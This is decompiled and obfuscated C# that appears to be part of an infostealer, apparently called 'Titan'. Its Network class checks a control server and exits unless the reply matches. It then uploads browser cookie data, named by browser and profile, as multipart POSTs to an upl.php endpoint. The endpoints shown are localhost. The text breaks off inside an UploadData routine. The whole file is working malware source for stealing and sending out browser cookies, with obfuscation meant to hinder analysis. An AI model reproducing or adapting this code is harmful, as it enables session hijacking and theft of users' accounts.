using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Net;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading.Tasks;
using c.Json;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace NoName;

public static class Network
{
	[StructLayout(LayoutKind.Auto)]
	[CompilerGenerated]
	private struct _003CCheckServer_003Ed__7 : IAsyncStateMachine
	{
		public int _003C_003E1__state;

		public AsyncTaskMethodBuilder<bool> _003C_003Et__builder;

		private StringContent _003Ccontent_003E5__2;

		private HttpRequestMessage _003Crequest_003E5__3;

		private TaskAwaiter<HttpResponseMessage> _003C_003Eu__1;

		internal static object W4WhT0fIgRpwnq3f0Py;

		private void MoveNext()
		{
			//IL_009f: Unknown result type (might be due to invalid IL or missing references)
			//IL_00a9: Expected O, but got Unknown
			//IL_01ae: Unknown result type (might be due to invalid IL or missing references)
			//IL_01b3: Unknown result type (might be due to invalid IL or missing references)
			//IL_01bf: Expected O, but got Unknown
			//IL_01c4: Expected O, but got Unknown
			int num = _003C_003E1__state;
			bool result = default(bool);
			try
			{
				int num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 == 0)
				{
					num2 = 0;
				}
				switch (num2)
				{
				default:
					try
					{
						List<(string, string)> list = default(List<(string, string)>);
						if (num != 0)
						{
							string item = uVg4QGFFC(1);
							int num3 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4e5b2f2d2a2647f08b802ae3025c54f8 == 0)
							{
								num3 = 1;
							}
							while (true)
							{
								switch (num3)
								{
								default:
									_003Ccontent_003E5__2 = new StringContent("", Encoding.UTF8, "application/json");
									num3 = 2;
									continue;
								case 1:
									list = new List<(string, string)>
									{
										("ai", "nfsnlksmfsTIT"),
										("bl", "Titan"),
										("FM", item)
									};
									num3 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_30f578e94a0f44679ce3bd7f605d71aa != 0)
									{
										num3 = 0;
									}
									continue;
								case 2:
									break;
								}
								break;
							}
						}
						try
						{
							if (num == 0)
							{
								int num4 = 1;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9c609351723746c3acf0c81bb30a638d == 0)
								{
									num4 = 1;
								}
								switch (num4)
								{
								case 1:
									goto IL_01d0;
								}
							}
							HttpRequestMessage val = new HttpRequestMessage(HttpMethod.Post, "http://localhost:8080/");
							DRvOuwftDXCuA3prW9A((object)val, _003Ccontent_003E5__2);
							_003Crequest_003E5__3 = val;
							goto IL_01d0;
							IL_01d0:
							try
							{
								TaskAwaiter<HttpResponseMessage> awaiter = default(TaskAwaiter<HttpResponseMessage>);
								if (num == 0)
								{
									awaiter = _003C_003Eu__1;
									_003C_003Eu__1 = default(TaskAwaiter<HttpResponseMessage>);
									num = (_003C_003E1__state = -1);
									goto IL_020a;
								}
								((HttpHeaders)jdWRnuMG0.DefaultRequestHeaders).Clear();
								int num5 = 2;
								goto IL_01e0;
								IL_020a:
								if (kkDprXfzpZqm05Sl5mq(awaiter.GetResult()) != (HttpStatusCode)418)
								{
									FljL6R3JASIHmrx2IEZ(0);
									num5 = 1;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 == 0)
									{
										num5 = 5;
									}
									goto IL_01e0;
								}
								goto IL_026d;
								IL_026d:
								result = true;
								num5 = 7;
								goto IL_01e0;
								IL_01e0:
								while (true)
								{
									switch (num5)
									{
									default:
										return;
									case 0:
										return;
									case 1:
										_003C_003Et__builder.AwaitUnsafeOnCompleted(ref awaiter, ref this);
										num5 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_45f5c1dbf8214b60ad014de636bf47a0 == 0)
										{
											num5 = 0;
										}
										continue;
									case 2:
									{
										List<(string, string)>.Enumerator enumerator = list.GetEnumerator();
										try
										{
											while (enumerator.MoveNext())
											{
												(string, string) current = enumerator.Current;
												string item2 = current.Item1;
												string item3 = current.Item2;
												string text = Mdl1g9beJ(item2);
												int num6 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d82f76cc7f65446ba4ea176f812ac2c5 != 0)
												{
													num6 = 0;
												}
												while (true)
												{
													switch (num6)
													{
													case 1:
														break;
													default:
														BlT5oAfnTCxMUMvJVYU(jdWRnuMG0.DefaultRequestHeaders, text, item3);
														num6 = 1;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_833ce51a6cb04c33bf143f6377223088 == 0)
														{
															num6 = 1;
														}
														continue;
													}
													break;
												}
											}
										}
										finally
										{
											if (num < 0)
											{
												((IDisposable)enumerator/*cast due to .constrained prefix*/).Dispose();
												int num7 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_58b1e0785b75430b8d08c9ece5690aa4 == 0)
												{
													num7 = 0;
												}
												switch (num7)
												{
												case 0:
													break;
												}
											}
										}
										awaiter = jdWRnuMG0.SendAsync(_003Crequest_003E5__3).GetAwaiter();
										num5 = 6;
										continue;
									}
									case 5:
										break;
									case 3:
										_003C_003Eu__1 = awaiter;
										num5 = 1;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4cff63ae82de48288c4cb1d60d5cdf5f != 0)
										{
											num5 = 1;
										}
										continue;
									case 6:
										goto IL_02a1;
									case 4:
										num = (_003C_003E1__state = 0);
										num5 = 3;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9a4588a8474743498d0eb0c44757fd4e == 0)
										{
											num5 = 3;
										}
										continue;
									case 7:
										goto end_IL_01d0;
									}
									break;
									IL_02a1:
									if (!awaiter.IsCompleted)
									{
										num5 = 4;
										continue;
									}
									goto IL_020a;
								}
								goto IL_026d;
								end_IL_01d0:;
							}
							finally
							{
								if (num < 0)
								{
									int num8 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_567162420346492c818c0ca907fb2d4b != 0)
									{
										num8 = 0;
									}
									while (true)
									{
										switch (num8)
										{
										default:
											if (_003Crequest_003E5__3 != null)
											{
												((IDisposable)_003Crequest_003E5__3).Dispose();
												num8 = 1;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_94a30ecfe108445793116c16689f40cf == 0)
												{
													num8 = 0;
												}
												continue;
											}
											break;
										case 1:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (num < 0 && _003Ccontent_003E5__2 != null)
							{
								((IDisposable)_003Ccontent_003E5__2).Dispose();
								int num9 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9e71c73daa7044aaabfed909d2785f28 != 0)
								{
									num9 = 0;
								}
								switch (num9)
								{
								case 0:
									break;
								}
							}
						}
					}
					catch
					{
						Environment.Exit(0);
						int num10 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 != 0)
						{
							num10 = 0;
						}
						result = num10 switch
						{
							_ => false, 
						};
					}
					break;
				}
			}
			catch (Exception exception)
			{
				int num11 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ab0c9c71a89142dab1bfa949567faaa4 != 0)
				{
					num11 = 0;
				}
				switch (num11)
				{
				}
				_003C_003E1__state = -2;
				_003C_003Et__builder.SetException(exception);
				return;
			}
			while (true)
			{
				_003C_003E1__state = -2;
				_003C_003Et__builder.SetResult(result);
				int num12 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_472cc26fc48b4b2d902359cfa0358623 == 0)
				{
					num12 = 0;
				}
				switch (num12)
				{
				default:
					return;
				case 0:
					return;
				case 1:
					break;
				}
			}
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine stateMachine)
		{
			_003C_003Et__builder.SetStateMachine(stateMachine);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine stateMachine)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(stateMachine);
		}

		internal static void DRvOuwftDXCuA3prW9A(object P_0, object P_1)
		{
			((HttpRequestMessage)P_0).Content = (HttpContent)P_1;
		}

		internal static void BlT5oAfnTCxMUMvJVYU(object P_0, object P_1, object P_2)
		{
			((HttpHeaders)P_0).Add((string)P_1, (string)P_2);
		}

		internal static HttpStatusCode kkDprXfzpZqm05Sl5mq(object P_0)
		{
			return ((HttpResponseMessage)P_0).StatusCode;
		}

		internal static void FljL6R3JASIHmrx2IEZ(int P_0)
		{
			Environment.Exit(P_0);
		}

		internal static bool Jlabm9fQAU7vDcfeokL()
		{
			return W4WhT0fIgRpwnq3f0Py == null;
		}

		internal static object ikCK2sfArDL9KOiCN0i()
		{
			return W4WhT0fIgRpwnq3f0Py;
		}
	}

	[StructLayout(LayoutKind.Auto)]
	[CompilerGenerated]
	private struct _003CUploadCookie_003Ed__10 : IAsyncStateMachine
	{
		public int _003C_003E1__state;

		public AsyncTaskMethodBuilder<bool> _003C_003Et__builder;

		public int partNumber;

		public string browserName;

		public string profile;

		public string cookieData;

		private MultipartFormDataContent _003CmultipartContent_003E5__2;

		private HttpRequestMessage _003Crequest_003E5__3;

		private TaskAwaiter<HttpResponseMessage> _003C_003Eu__1;

		internal static object a2OrQj3NpARYSMe6oAi;

		private void MoveNext()
		{
			//IL_00d9: Unknown result type (might be due to invalid IL or missing references)
			//IL_00e3: Expected O, but got Unknown
			//IL_020c: Unknown result type (might be due to invalid IL or missing references)
			//IL_0211: Unknown result type (might be due to invalid IL or missing references)
			//IL_0222: Expected O, but got Unknown
			//IL_02f1: Unknown result type (might be due to invalid IL or missing references)
			//IL_02f8: Expected O, but got Unknown
			//IL_01f2: Unknown result type (might be due to invalid IL or missing references)
			//IL_01fc: Expected O, but got Unknown
			//IL_02a5: Unknown result type (might be due to invalid IL or missing references)
			//IL_02aa: Unknown result type (might be due to invalid IL or missing references)
			//IL_02b5: Unknown result type (might be due to invalid IL or missing references)
			//IL_02d1: Expected O, but got Unknown
			int num = 1;
			int num2 = num;
			bool result = default(bool);
			int num3 = default(int);
			ByteArrayContent val = default(ByteArrayContent);
			List<(string, string)>.Enumerator enumerator = default(List<(string, string)>.Enumerator);
			List<(string, string)> list = default(List<(string, string)>);
			TaskAwaiter<HttpResponseMessage> awaiter = default(TaskAwaiter<HttpResponseMessage>);
			while (true)
			{
				switch (num2)
				{
				case 2:
					_003C_003Et__builder.SetResult(result);
					return;
				case 1:
					num3 = _003C_003E1__state;
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_99ce07bc493449f0b310f60ae7f79e04 != 0)
					{
						num2 = 0;
					}
					continue;
				}
				try
				{
					int num4 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a849996e41fa467d89f39224cc60ea65 == 0)
					{
						num4 = 0;
					}
					switch (num4)
					{
					default:
						try
						{
							int num5;
							if (num3 == 0)
							{
								num5 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9ba120a1cd824217a1d28ab782973e99 != 0)
								{
									num5 = 0;
								}
								goto IL_0095;
							}
							goto IL_00b3;
							IL_0095:
							while (true)
							{
								switch (num5)
								{
								case 3:
									break;
								case 4:
								{
									string text3 = (string)AVoDou3KIApovPKd9IY("----WebKitFormBoundary", OSW7Uu3M8XFvJZ8lKpP(pTDYJl38LwnIfIeUm3V().ToString("N"), 0, 16));
									_003CmultipartContent_003E5__2 = new MultipartFormDataContent(text3);
									num5 = 1;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8b27bc03e93945f9afbdd4d2b3e1912e != 0)
									{
										num5 = 0;
									}
									continue;
								}
								default:
									num5 = 2;
									continue;
								case 2:
									try
									{
										if (num3 != 0)
										{
											int num6 = 3;
											while (true)
											{
												switch (num6)
												{
												default:
													_003Crequest_003E5__3 = new HttpRequestMessage(HttpMethod.Post, "http://localhost:8081/upl.php")
													{
														Content = (HttpContent)(object)_003CmultipartContent_003E5__2
													};
													num6 = 1;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0da315849de54ed684f9b65d215cef82 != 0)
													{
														num6 = 0;
													}
													continue;
												case 3:
												{
													string text = (string)MB6tZ43SkJxPAxBKXfb(browserName.ToLower(), "_", profile.ToLower(), ".txt");
													val = new ByteArrayContent(Encoding.UTF8.GetBytes(cookieData));
													T85cQ93LQjWy5IWrFYq(((HttpContent)val).Headers, (object)new MediaTypeHeaderValue("text/plain"));
													g25RZD3UCuvcJhrWoCv(ug6AON3Gey708PJ8UOk(val), (object)new ContentDispositionHeaderValue("form-data")
													{
														Name = "\"file\"",
														FileName = (string)f1DRR53p4U3iywqHQPe("\"", text, "\"")
													});
													num6 = 2;
													continue;
												}
												case 2:
													((MultipartContent)_003CmultipartContent_003E5__2).Add((HttpContent)(object)val);
													num6 = 0;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_27e2f97a6a454f4198de39f3e988ae97 != 0)
													{
														num6 = 0;
													}
													continue;
												case 1:
													break;
												}
												break;
											}
										}
										try
										{
											int num7;
											if (num3 != 0)
											{
												((HttpHeaders)tBCSyL3BThwBuFsNMkg(jdWRnuMG0)).Clear();
												enumerator = list.GetEnumerator();
												num7 = 4;
												goto IL_030e;
											}
											goto IL_04d6;
											IL_04d6:
											awaiter = _003C_003Eu__1;
											num7 = 3;
											goto IL_030e;
											IL_030e:
											while (true)
											{
												switch (num7)
												{
												case 4:
													try
													{
														while (true)
														{
															if (!enumerator.MoveNext())
															{
																int num8 = 1;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9ba120a1cd824217a1d28ab782973e99 == 0)
																{
																	num8 = 1;
																}
																switch (num8)
																{
																case 1:
																	goto end_IL_03c3;
																}
															}
															(string, string) current = enumerator.Current;
															string item = current.Item1;
															string item2 = current.Item2;
															string text2 = Mdl1g9beJ(item);
															lg8gXm3j7useBr1MFxL(jdWRnuMG0.DefaultRequestHeaders, text2, item2);
															continue;
															end_IL_03c3:
															break;
														}
													}
													finally
													{
														if (num3 < 0)
														{
															int num9 = 0;
															if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_99ce07bc493449f0b310f60ae7f79e04 != 0)
															{
																num9 = 0;
															}
															switch (num9)
															{
															default:
																((IDisposable)enumerator/*cast due to .constrained prefix*/).Dispose();
																break;
															}
														}
													}
													goto case 1;
												case 5:
													_003C_003Eu__1 = awaiter;
													_003C_003Et__builder.AwaitUnsafeOnCompleted(ref awaiter, ref this);
													return;
												default:
													if (!awaiter.IsCompleted)
													{
														num3 = (_003C_003E1__state = 0);
														num7 = 5;
														continue;
													}
													goto IL_04b4;
												case 3:
													_003C_003Eu__1 = default(TaskAwaiter<HttpResponseMessage>);
													num7 = 6;
													continue;
												case 6:
													num3 = (_003C_003E1__state = -1);
													goto IL_04b4;
												case 2:
													break;
												case 1:
													{
														awaiter = jdWRnuMG0.SendAsync(_003Crequest_003E5__3).GetAwaiter();
														num7 = 0;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1cf707a306354b369d4e8615759843cd == 0)
														{
															num7 = 0;
														}
														continue;
													}
													IL_04b4:
													result = nHYLK53YDZrHdGa29kW(awaiter.GetResult());
													goto end_IL_030e;
												}
												goto IL_04d6;
												continue;
												end_IL_030e:
												break;
											}
										}
										finally
										{
											if (num3 < 0 && _003Crequest_003E5__3 != null)
											{
												int num10 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_2b2368c4632a4edc8d5c60a220a7e38a == 0)
												{
													num10 = 0;
												}
												switch (num10)
												{
												default:
													QqRCYq3fETPpA5dfPSx(_003Crequest_003E5__3);
													break;
												}
											}
										}
									}
									finally
									{
										if (num3 < 0)
										{
											if (_003CmultipartContent_003E5__2 == null)
											{
												int num11 = 1;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6469278c15814696ac48335a22eea3f3 != 0)
												{
													num11 = 1;
												}
												switch (num11)
												{
												case 1:
													goto end_IL_05a5;
												}
											}
											((IDisposable)_003CmultipartContent_003E5__2).Dispose();
										}
										end_IL_05a5:;
									}
									goto end_IL_0095;
								}
								goto IL_00b3;
								continue;
								end_IL_0095:
								break;
							}
							goto end_IL_006b;
							IL_00b3:
							string item3 = (string)hvUVCV3if7iCn4yBGOy(partNumber);
							list = ((partNumber == 1) ? new List<(string, string)>
							{
								("ai", "nfsnlksmfsTIT"),
								("bl", "Titan"),
								("FM", item3)
							} : new List<(string, string)> { ("FM", item3) });
							num5 = 4;
							goto IL_0095;
							end_IL_006b:;
						}
						catch
						{
							int num12 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 == 0)
							{
								num12 = 0;
							}
							result = num12 switch
							{
								_ => false, 
							};
						}
						break;
					}
				}
				catch (Exception exception)
				{
					_003C_003E1__state = -2;
					_003C_003Et__builder.SetException(exception);
					int num13 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_fa696acb46434152bc843d7fd4ea66e4 != 0)
					{
						num13 = 0;
					}
					switch (num13)
					{
					case 0:
						break;
					}
					return;
				}
				_003C_003E1__state = -2;
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b8f757b1bb0e439590d062ef1dfd1ea8 == 0)
				{
					num2 = 2;
				}
			}
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine stateMachine)
		{
			_003C_003Et__builder.SetStateMachine(stateMachine);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine stateMachine)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(stateMachine);
		}

		internal static object hvUVCV3if7iCn4yBGOy(int P_0)
		{
			return uVg4QGFFC(P_0);
		}

		internal static Guid pTDYJl38LwnIfIeUm3V()
		{
			return Guid.NewGuid();
		}

		internal static object OSW7Uu3M8XFvJZ8lKpP(object P_0, int P_1, int P_2)
		{
			return ((string)P_0).Substring(P_1, P_2);
		}

		internal static object AVoDou3KIApovPKd9IY(object P_0, object P_1)
		{
			return (string?)P_0 + (string?)P_1;
		}

		internal static object MB6tZ43SkJxPAxBKXfb(object P_0, object P_1, object P_2, object P_3)
		{
			return (string?)P_0 + (string?)P_1 + (string?)P_2 + (string?)P_3;
		}

		internal static void T85cQ93LQjWy5IWrFYq(object P_0, object P_1)
		{
			((HttpContentHeaders)P_0).ContentType = (MediaTypeHeaderValue)P_1;
		}

		internal static object ug6AON3Gey708PJ8UOk(object P_0)
		{
			return ((HttpContent)P_0).Headers;
		}

		internal static object f1DRR53p4U3iywqHQPe(object P_0, object P_1, object P_2)
		{
			return (string?)P_0 + (string?)P_1 + (string?)P_2;
		}

		internal static void g25RZD3UCuvcJhrWoCv(object P_0, object P_1)
		{
			((HttpContentHeaders)P_0).ContentDisposition = (ContentDispositionHeaderValue)P_1;
		}

		internal static object tBCSyL3BThwBuFsNMkg(object P_0)
		{
			return ((HttpClient)P_0).DefaultRequestHeaders;
		}

		internal static void lg8gXm3j7useBr1MFxL(object P_0, object P_1, object P_2)
		{
			((HttpHeaders)P_0).Add((string)P_1, (string)P_2);
		}

		internal static bool nHYLK53YDZrHdGa29kW(object P_0)
		{
			return ((HttpResponseMessage)P_0).IsSuccessStatusCode;
		}

		internal static void QqRCYq3fETPpA5dfPSx(object P_0)
		{
			((IDisposable)P_0).Dispose();
		}

		internal static bool HWHu3C3Zxckfbk1oDUo()
		{
			return a2OrQj3NpARYSMe6oAi == null;
		}

		internal static object cOJiGL3uLGOOYL0nMdX()
		{
			return a2OrQj3NpARYSMe6oAi;
		}
	}

	[StructLayout(LayoutKind.Auto)]
	[CompilerGenerated]
	private struct _003CUploadCookies_003Ed__11 : IAsyncStateMachine
	{
		public int _003C_003E1__state;

		public AsyncTaskMethodBuilder<bool> _003C_003Et__builder;

		public List<Dictionary<string, object>> cookieDataList;

		private bool _003CallSuccess_003E5__2;

		private List<Dictionary<string, object>>.Enumerator _003C_003E7__wrap2;

		private TaskAwaiter<bool> _003C_003Eu__1;

		private static object KjJATX33gHTCBGiWA7l;

		private void MoveNext()
		{
			int num = 1;
			int num2 = num;
			int num3 = default(int);
			TaskAwaiter<bool> awaiter = default(TaskAwaiter<bool>);
			bool result = default(bool);
			while (true)
			{
				switch (num2)
				{
				case 1:
					num3 = _003C_003E1__state;
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c5013d3477cd4dce809503d44a985baf == 0)
					{
						num2 = 0;
					}
					continue;
				default:
					try
					{
						int num5;
						if (num3 != 0)
						{
							int num4 = 2;
							num5 = num4;
							goto IL_0070;
						}
						goto IL_0101;
						IL_0101:
						try
						{
							if (num3 == 0)
							{
								goto IL_0239;
							}
							goto IL_02b4;
							IL_0239:
							awaiter = _003C_003Eu__1;
							int num6 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b16209f2f554a28b04d58d4b485e52c == 0)
							{
								num6 = 0;
							}
							goto IL_0111;
							IL_02b4:
							if (!_003C_003E7__wrap2.MoveNext())
							{
								num6 = 7;
								goto IL_0111;
							}
							goto IL_0260;
							IL_0111:
							while (true)
							{
								switch (num6)
								{
								case 4:
									num3 = (_003C_003E1__state = -1);
									num6 = 2;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_21971cf0b6d74b44819a931d80f1ffb6 == 0)
									{
										num6 = 2;
									}
									continue;
								default:
									_003C_003Eu__1 = default(TaskAwaiter<bool>);
									num6 = 4;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 != 0)
									{
										num6 = 4;
									}
									continue;
								case 1:
									_003C_003Et__builder.AwaitUnsafeOnCompleted(ref awaiter, ref this);
									return;
								case 2:
									break;
								case 5:
									goto IL_0239;
								case 6:
									goto IL_0260;
								case 3:
									goto IL_02b4;
								case 7:
									goto end_IL_0101;
								}
								break;
							}
							goto IL_0217;
							IL_0217:
							if (!awaiter.GetResult())
							{
								_003CallSuccess_003E5__2 = false;
							}
							goto IL_02b4;
							IL_0260:
							Dictionary<string, object> current = _003C_003E7__wrap2.Current;
							awaiter = UploadCookie(browserName: current["BrowserName"].ToString(), profile: current["Profile"].ToString(), cookieData: current["CookieData"].ToString(), partNumber: 3).GetAwaiter();
							if (!awaiter.IsCompleted)
							{
								num3 = (_003C_003E1__state = 0);
								_003C_003Eu__1 = awaiter;
								num6 = 1;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4cff63ae82de48288c4cb1d60d5cdf5f != 0)
								{
									num6 = 1;
								}
								goto IL_0111;
							}
							goto IL_0217;
							end_IL_0101:;
						}
						finally
						{
							if (num3 < 0)
							{
								((IDisposable)_003C_003E7__wrap2/*cast due to .constrained prefix*/).Dispose();
							}
						}
						_003C_003E7__wrap2 = default(List<Dictionary<string, object>>.Enumerator);
						num5 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b384a19ad3b8411db24468d79bd4921b == 0)
						{
							num5 = 0;
						}
						goto IL_0070;
						IL_0070:
						while (true)
						{
							switch (num5)
							{
							case 2:
								_003CallSuccess_003E5__2 = true;
								_003C_003E7__wrap2 = cookieDataList.GetEnumerator();
								num5 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ad4d9c642ee548ff974c9e2ab1955dc1 != 0)
								{
									num5 = 1;
								}
								continue;
							default:
								result = _003CallSuccess_003E5__2;
								goto end_IL_0070;
							case 1:
								break;
							}
							goto IL_0101;
							continue;
							end_IL_0070:
							break;
						}
					}
					catch (Exception exception)
					{
						int num7 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 == 0)
						{
							num7 = 0;
						}
						switch (num7)
						{
						}
						_003C_003E1__state = -2;
						_003C_003Et__builder.SetException(exception);
						return;
					}
					break;
				case 2:
					break;
				}
				break;
			}
			_003C_003E1__state = -2;
			_003C_003Et__builder.SetResult(result);
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine stateMachine)
		{
			_003C_003Et__builder.SetStateMachine(stateMachine);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine stateMachine)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(stateMachine);
		}

		internal static bool LbJ0CO3rAEh4nAXoYEL()
		{
			return KjJATX33gHTCBGiWA7l == null;
		}

		internal static object VGmN6r30AJ0wjj3LqIm()
		{
			return KjJATX33gHTCBGiWA7l;
		}
	}

	[StructLayout(LayoutKind.Auto)]
	[CompilerGenerated]
	private struct _003CUploadData_003Ed__8 : IAsyncStateMachine
	{
		public int _003C_003E1__state;

		public AsyncTaskMethodBuilder<bool> _003C_003Et__builder;

		public int partNumber;

		public Dictionary<string, object> data;

		private HttpClient _003Cclient_003E5__2;

		private StringContent _003Ccontent_003E5__3;

		private HttpRequestMessage _003Crequest_003E5__4;

		private TaskAwaiter<HttpResponseMessage> _003C_003Eu__1;

		private static object bh0SqA3oYa29YHTBldo;

		private void MoveNext()
		{
			//IL_0134: Unknown result type (might be due to invalid IL or missing references)
			//IL_0139: Unknown result type (might be due to invalid IL or missing references)
			//IL_0152: Expected O, but got Unknown
			//IL_024e: Unknown result type (might be due to invalid IL or missing references)
			//IL_0258: Expected O, but got Unknown
			//IL_02a5: Unknown result type (might be due to invalid IL or missing references)
			//IL_02aa: Unknown result type (might be due to invalid IL or missing references)
			//IL_02bb: Expected O, but got Unknown
			int num = 1;
			int num2 = num;
			int num3 = default(int);
			string text = default(string);
			Dictionary<string, object> value = default(Dictionary<string, object>);
